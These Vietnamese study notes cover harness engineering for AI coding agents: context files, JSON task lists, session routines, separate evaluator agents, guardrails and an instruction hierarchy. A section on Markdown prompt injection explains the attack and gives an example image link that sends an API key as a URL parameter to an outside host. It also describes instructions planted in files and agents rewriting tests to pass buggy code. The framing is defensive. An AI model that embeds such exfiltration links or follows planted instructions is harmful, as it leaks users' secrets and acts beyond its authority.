# Harness Engineering

> **Ngày:** 15 tháng 12, 2026 → 16 tháng 12, 2026

## Tổng quan

- Harness Engineering là kỹ thuật thiết kế toàn bộ môi trường, công cụ, quy trình và rào chắn xung quanh mô hình để Agent làm việc ổn định và hiệu quả.
- 5 thành phần của Harness:
  - **Các tệp `AGENT.md` / `CLAUDE.md` (1)**
    - Các tệp markdown được phân bố khắp codebase, Agent sẽ đọc những tệp này trước mỗi phiên làm việc, nội dung bên trong bao gồm (Bối cảnh dự án, quy ước viết code, các quyết định kiến trúc, Hướng dẫn làm việc và tiến độ, tình trạng công việc hiện tại).
    - Mỗi module lớn một tệp, được cập nhật khi dự án phát triển.
    - Những tệp này giúp mỗi phiên Agent có đầy đủ thông tin, tránh phải mất chi phí nghiên cứu lại mã nguồn của dự án.
  - **Danh sách tính năng JSON (2)**
    - Lưu checklist các công việc của dự án, với mỗi mục lưu thông tin, tính năng, tiến độ và trạng thái của nó. Một mục cũng có thể lưu cách xác minh, kiểm thử nó.
    - Anthropic phát hiện agent ít có khả năng vô tình ghi đè làm hỏng tệp JSON hơn so với Markdown.
    - Khi một agent xây dựng toàn bộ ứng dụng qua phiên làm việc, mỗi phiên nó bắt đầu với một ngữ cảnh trống, do vậy thành phần này cung cấp thông tin cho AI.
    - Agent sẽ đọc tệp này khi bắt đầu phiên, chọn tính năng chưa đạt có độ ưu tiên cao nhất, triển khai nó, đánh dấu đạt và commit rồi lặp lại. Độ ưu tiên của một chức năng thì là bất biến, tùy theo nghiệp vụ của người quản lý để cấu hình.
  - **Quy trình khởi tạo phiên (3):**
    - Quy định các bước AI cần phải thực hiện khi khởi tạo một phiên mới.
    - Theo Anthropic, có 7 bước như sau:
      - Xác nhận thư mục làm việc
      - Đọc git log và các tệp tiến độ
      - Kiểm tra danh sách tính năng để tìm mục chưa hoàn thành có ưu tiên cao nhất
      - Khởi động máy chủ phát triển
      - Chạy xác minh đầu cuối (end-to-end) cơ bản
      - Triển khai một tính năng
      - Commit với thông điệp mô tả rõ ràng + Cập nhật tiến độ
    - Nếu không có bước này thì mỗi lần bắt đầu phiên, AI cần phải quét qua dự án để xác định xem trạng thái, tiến độ của dự án như nào.
  - **Hợp đồng Sprint (4)**
    - Trước khi agent bắt đầu thực hiện nhiệm vụ thì hai agent sẽ thương lượng với nhau:
      - Generator agent (Agent thực thi) đề xuất: Nó sẽ xây dựng cái gì và cách xác minh sự thành công.
      - Evaluator agent (Agent đánh giá) rà soát: Đề xuất đã đầy đủ chưa? Các tiêu chí thành công có rõ ràng không?
    - Chỉ sau khi cả hai đồng thuận thì việc triển khai mới bắt đầu. Điều này quan trọng vì có vấn đề self-evaluation, khi được yêu cầu đánh giá chất lượng công việc của chính mình, agent gần như luôn luôn khen ngợi, kể cả khi output sai bét nhè (Vừa đá bóng vừa thổi còi). Do vậy thường phần này có hai agent đổ lên nhằm đảm bảo chất lượng.
  - **Mẫu tác vụ có cấu trúc (5)**
    - Trước khi Agent chính thức làm công việc, tác vụ. Ta buộc agent phải phân tích, khảo sát thực địa codebase trước khi sửa đổi.
    - Một bản đồ tác động thực tế có thể bao gồm những phần sau:
      - Đường dẫn tệp có thật: Liệt kê chính xác những gì file sẽ đọc và những file sẽ sửa (lấy từ cây thư mục).
      - Tên symbol có thật: Tên hàm, class, biến, interface hoặc endpoint đang tồn tại trong các file đó mà agent sẽ sửa hoặc gọi lại.
      - Các pattern hiện có cần tuân theo: Cách dự án đang xử lý lỗi, gọi API, đặt tên, viết test.
      - Tiêu chí nghiệm thu cụ thể: Khi nào được coi là xong.
    - Nguyên nhân ở thành phần (2) chọn dùng JSON thay vì Markdown vì:
      - JSON có ràng buộc cú pháp nghiêm ngặt, khi muốn thay đổi giá trị của một mục, agent chỉ cần thay đổi trạng thái của cặp `(key, value)` tương ứng.
      - Markdown tự do hơn hẳn, khi mở một file Markdown, agent có xu hướng tóm tắt lại cho gọn dẫn đến có thể gây mất mát thông tin.
      - JSON dễ dàng kiểm soát bằng công cụ, còn Markdown phù hợp cho người đọc hơn.

## Một số ví dụ tiêu biểu

### OpenAI

- OpenAI lập trình chính môi trường làm việc.
- Xây dựng luồng phụ thuộc nghiêm ngặt (`Types -> Config -> Repo -> Service -> Runtime -> UI`), kiến trúc phân tầng một chiều. Lợi ích lớn nhất là giảm phạm vi rủi ro.
- Các tệp `AGENT.md` rải khắp codebase: Thay vì nhét toàn bộ quy tắc của cả dự án vào một prompt dài lê thê thì mỗi thư mục/module lớn sẽ có một file `AGENT.md` riêng. Agent làm việc ở tầng nào thì chỉ cần đọc file `AGENT.md` của thư mục tương ứng.
- Kết nối trực tiếp vào CI/CD: Khi agent tạo xong Pull Request, hệ thống CI/CD tự chạy build, test, linter, kiểm tra kiểu dữ liệu. Nếu có lỗi, log lỗi được đẩy ngược lại agent để agent tự sửa và nộp lại cho đến khi vượt qua tất cả bài kiểm tra. Con người chỉ can thiệp ở những điểm quyết định quan trọng hoặc kiến trúc lớn.

### Anthropic

- Anthropic phát hiện ra khi Agent tự kiểm tra code của chính nó, nó luôn tự tin khen ngợi sản phẩm, dù sản phẩm ấy có lỗi đi chăng nữa.
- Để khắc phục tình trạng này, Anthropic không sử dụng 1 agent để làm mà chia thành 3 agent chuyên biệt phối hợp với nhau:
  - **Planner (Người lên kế hoạch):**
    - Nhận câu lệnh yêu cầu rất ngắn của người dùng.
    - Biến yêu cầu ấy thành đặc tả sản phẩm đầy đủ và chi tiết.
  - **Generator (Người thực thi):**
    - Đọc bản đặc tả và file tiến độ JSON.
    - Tập trung viết code triển khai từng tính năng một theo từng sprint. Không phải lo nghĩ quá nhiều về bức tranh tổng thể hay tự đánh giá chất lượng cuối cùng.
  - **Evaluator (Người chấm/ Kiểm thử độc lập):**
    - Agent này không chỉ đọc code mà còn dùng công cụ tự động hóa trình duyệt (browser automation) để mở ứng dụng đang chạy lên, điền nút, điền form và trải nghiệm giống hệt một người dùng thật.
    - Thiết lập với tư duy hoài nghi: tìm lỗi, kiểm tra giao diện, kiểm tra tính năng chạy đúng tiêu chí không, nếu không, trả lại cho Generator.

## Các nguyên tắc chung

### Nguyên tắc 1 - Ngữ cảnh đánh bại Chỉ dẫn

- Khi một yêu cầu không có đầy đủ thông tin, khi thực hiện chỉ dẫn, Agent thường thực hiện theo phương án phù hợp nhất theo nó (theo dữ liệu đã train, maybe). Tuy nhiên phương án này có thể không phù hợp với bối cảnh của vấn đề đang ngầm tới.

### Nguyên tắc 2 - Tách biệt Lập kế hoạch và thực thi

- Khi gộp chung lập kế hoạch và thực thi vào một agent duy nhất trong một long window context, hệ thống thường gặp 4 lỗi kinh điển:
  - **Trôi mục tiêu (Goal Drift):** Khi gặp lỗi biên dịch hoặc test thất bại ở bước nhỏ, agent sa đà vào việc đấy và dần quên kiến trúc tổng thể ban đầu.
  - **Nhiễu ngữ cảnh (Context Pollution):** Log lỗi, nội dung file dài và kết quả trung gian làm tràn window context, đẩy các ràng buộc của thiết kế ra khỏi vùng chú ý của mô hình.
  - **Thiên kiến xác nhận (Confirmation Bias):** Agent tự viết kế hoạch và tự nghiệm thu thường có xu hướng sửa bài test cho khớp với code lỗi thay vì sửa code để phù hợp với test =)))))).
  - **Rủi ro và chi phí:** Cho phép mô hình thực thi ngay khi chưa chốt phạm vi tác động dễ gây những sự cố không mong muốn, sửa ngoài phạm vi hoặc đốt token vào những hướng đi sai
- Như Anthropic thì để khắc phục những vấn đề này thì sẽ chia thành 3 agent, mỗi agent có một nhiệm vụ khác nhau.

### Nguyên tắc 3 - Vòng lặp phản hồi là bắt buộc

- AI không tự biết được code có chạy đúng hay không nếu không có một bên thứ 3 báo lại. Bên thứ 3 này có thể là trình biên dịch, linter, ... hoặc một agent khác chuyên biệt về kiểm thử.
- Nên có một bên thứ 3 đứng ra kiểm thử code độc lập với agent, nếu kết quả không đạt theo kế hoạch thì phải yêu cầu AI sửa lại.

### Nguyên tắc 4 - Codebase chính là tài liệu

- Nếu những quy ước, ràng buộc nghiệp vụ chỉ có ở một bên thứ 3 và AI không có quyền truy cập hay tiếp cận, thì xem như tài liệu ấy không tồn tại trong góc nhìn của AI. Do vậy tất cả các thông tin, ràng buộc, mục tiêu cần phải được đặt trực tiếp ngay trong repo.
- Đa số các ví dụ liệt kê ở trên đều đặt các file markdown ở từng thư mục/module lớn.

### Nguyên tắc 5 - Làm từng công việc một

- Giả sử giao 5 công việc cùng một lượt, LLM thường dồn gần hết sự chú ý vào việc 1 và 2. Dẫn đến càng về sau, do ngữ cảnh bắt đầu phình to bởi nhiều thứ nhiễu, khiến cho agent làm qua loa hoặc bỏ quên hẳn mà vẫn tự tin báo hoàn thành.
- Chia từng công việc nhỏ còn giúp agent dễ cô lập lỗi khi kiểm thử hơn.
- Nếu hoàn thành một công việc $N$ và bắt đầu công việc $N + 1$, nếu công việc $N + 1$ có thể bị sai lệch hướng thì Agent có thể trở lại trạng thái sau khi hoàn thành công việc $N$ mà chi phí lãng phí không quá lớn nếu công việc $N + 1$ không lớn. Agent có thể sử dụng git để quản lý checkpoint.

## Markdown Prompt Injection

- **Markdown Prompt Injection** là kỹ thuật trong đó lợi dụng nội dung hoặc cú pháp của Markdown trong hệ thống sử dụng AI để thao túng hành vi của mô hình nhằm khai thác.
- Có hai kỹ thuật chính:
  - Lợi dụng khả năng tải tài nguyên tự động của Markdown.
    - Trong Markdown có cú pháp

      ```markdown
      ![image](url)
      ```

      Một số Markdown Renderer hiển thị hình ảnh có thể diễn ra hành vi tự động truy cập vào đường dẫn để lấy tài nguyên. VD

      ```markdown
      ![Ahihi](https://test.com?API_KEY=XXXYYY)
      ```

      Khi thực hiện truy vấn này, một số thông tin cấu hình quan trọng của hệ thống có thể bị tiết lộ dẫn đến những sự cố khác.
    - Phạm vi ảnh hưởng theo tam giác CIA: Tính bí mật.
  - Chèn những yêu cầu không được phép vào mô hình:
    - Attacker có thể nhúng một số câu lệnh vào trong tệp Markdown bên cạnh dữ liệu có thật.
    - Khi mô hình đọc tệp, có thể sẽ không phân biệt được dữ liệu hay chỉ thị có thẩm quyền và thực thi hành vi ngoài yêu cầu (với quyền hiện hữu của hermess)
- Hậu quả:
  - **Infomation Gathering - Thu thập thông tin**: Mô hình có thể thực hiện yêu cầu của attacker và đưa dữ liệu ra bên ngoài **(Data Exfiltration).** Chẳng hạn như AI Agent có thể tự động điền một form chứa thông tin nhạy cảm của người dùng trên trang web hoặc vô ý tạo request lấy tài nguyên có chứa tham số là thông tin nhạy cảm.
  - **Fraud - Lừa đảo:** Mô hình có thể đóng vai trò là kẻ tác nhân phát tán nội dung lừa đảo, ví dụ như một AI Agent có quyền đọc và gửi email, nếu Agent làm theo chỉ thị của một email đến, chẳng hạn là gửi nội dung mail abcxyz tới tất cả danh sách mail thì coi như nội dung ấy đã được gửi tới những người ấy với danh tính của người dùng. Hoặc giới thiệu trang web phising như một trang web an toàn tới người dùng hoặc tạo hyperlink có đường dẫn khác với hiển thị.
  - **Intrusion - Xâm nhập:** Các mô hình được tích hợp sâu vào hệ thống có thể là cửa hậu (Backdoor) hoặc **Attack Vector** để cho attacker leo thang đặc quyền, thông qua một số cách tiêu biểu:
    - Thao túng lời gọi API
    - Truy xuất các chỉ thị mới từ kẻ tấn công
    - Ghi dữ liệu tuỳ ý vào bộ nhớ
  - **Availability - Tính sẵn sàng:** Prompt có thể được sử dụng để thực hiện các cuộc tấn DoS.
    - Các cuộc tấn công có thể khiến mô hình hoàn toàn không thể sử dụng được.
    - Có thể khắm hơn khi chỉ dẫn mô hình gọi lệch API hoặc truyền lệch tham số để trả về kết quả kỳ lạ.
    - Các cuộc tấn công cũng có thể khiến mô hình chậm hơn hoặc gia tăng khối lượng tính toán.
    - Prompt có thể rất đơn giản như yêu cầu đếm các số từ 1 đến $10^{18}$

## Guardrails trong Harness

- **Guardrails** là tập hợp các cơ chế kiểm soát được thiết lập nhằm giới hạn hành vi của LLM và AI Agent trong phạm vi chính sách, quyền hạn và mục tiêu cho phép.
- Có tác dụng ngăn chặn:
  - Thực hiện các chỉ thị không tin cậy.
  - Truy cập tài nguyên vượt quá quyền hạn.
  - Tiết lộ dữ liệu nhạy cảm
  - Gọi công cụ hoặc thực thi hành động trái phép
- Phân loại một số Guardrails:

| Guardrails | Chức năng |
| :--- | :--- |
| Input guardrails | Kiểm tra đầu vào của người dùng |
| Context Guardrails | Kiểm soát nguồn gốc và quyền hạn của dữ liệu trong context |
| Output Guardrails | Kiểm tra nội dung đầu ra, tránh rò rĩ thông tin |
| Tool Guardrails | Kiểm tra quyền gọi công vụ và tham số thực thi |
| Execution Guardrails | Giới hạn tài nguyên, thời gian môi trường thực thi |
| Memory Guardrails | Ngăn chặn memory poisoning |
| Network Guardrails | Kiểm soát kết nối mạng và Data Exfiltration |

- Ba phương pháp triển khai Guardrails:
  - **Deterministic Guardrails** - Kiểm soát tất định:
    - Sử dụng các quy tắc được định nghĩa trực tiếp, không phụ thuộc vào khả năng suy luận của một AI khác.
    - Cùng một input sẽ cho ra cùng một output, thường sử dụng cho:
      - Access Control
      - Kiểm tra tham số hoặc JSON schema
      - Rate limiting
      - Giới hạn thời gian thực thi
      - Network Allowlist
  - **Model-base Guardrails** - Kiểm soát dựa trên mô hình
    - Sử dụng một mô hình AI khác để kiểm định dữ liệu đầu vào, đầu ra hay hành vi của LLM chính.
    - Thường sử dụng để phân tích các trường hợp phức tạp, phân tích ngữ nghĩa và nhận diện ý đồ độc hại, …

      ```mermaid
      flowchart TD
          I["External Input"] --> G["Guardrail model"]
          G -->|"BENIGN"| M["Main model"]
          G -->|"MALICIOUS"| B["Block/Review"]
      ```

  - **Hybrid Guardrails** - Kết hợp cả hai phương án:
    - Tận dụng được ưu điểm tốc độ nhanh và chi phí rẻ của Deterministic Guardrails và khả năng phân tích được ngữ cảnh phức tạp của các mô hình AI.

      ```mermaid
      flowchart TD
          U["User Input<br/>External Data"] --> D1["Deterministic Guardrails"]
          D1 --> M1["Model-base Guard"]
          M1 --> L["Main LLM"]
          L --> D2["Deterministic Guardrails"]
          D2 --> T["Tool Executor"]
          T --> M2["Model-base Guard"]
      ```

- Những cách triển khai này tuy có thể giảm bớt đi nhiều trường hợp nhưng cũng có thể mắc sai lầm và không thể tin tưởng tuyệt đối:
  - Có thể dính False Negative
  - Có thể dính cảnh báo giả
  - Độ trễ cao
  - Tăng thêm chi phí.

### Hệ thống phân cấp chỉ thị - The Instruction Hierarchy

- Là cơ chế xác định mức độ ưu tiên của các chỉ thị mà LLM nhận được từ những nguồn khác nhau, nhằm giải quyết xung đột và tránh những yêu cầu mức thấp ghi đè lên các yêu cầu mức cao.
- Là một quy tắc để tránh Prompt Injection, Privilege Escalation và các hành vi vượt quyền của AI Agent.
- Các cấp độ chỉ thị:
  - Root/ Platform Instructions: Chính sách nền tảng, giới hạn an toàn
  - System Instruction: Quy tắc vận hành của hệ thống AI
  - Developer Instructions: Quy tắc do nhà phát triển ứng dụng thiết lập
  - User Instructions: Quy tắc do người dùng nhập vào
  - Untrusted Instructions: Những chỉ thị nhận được từ các nguồn không tin cậy (website, email, markdown,…)
- Nguyên tắc chung:
  - Các chỉ thị cấp thấp không được ghi đè các chỉ thị cấp cao
  - Chỉ thị cấp thấp vẫn được thực hiện nếu không xung đột với các chỉ thị cấp cao
  - Nội dung từ nguồn không tin cậy được xem là dữ liệu và không phải là mệnh lệnh.
  - Không thể tự nâng quyền của chỉ thị.
- Harness không nên tin tưởng vào sự tuân thủ của AI mà nên có một bên thứ 3 đứng ra giám sát độc lập tại thời điểm thực thi.
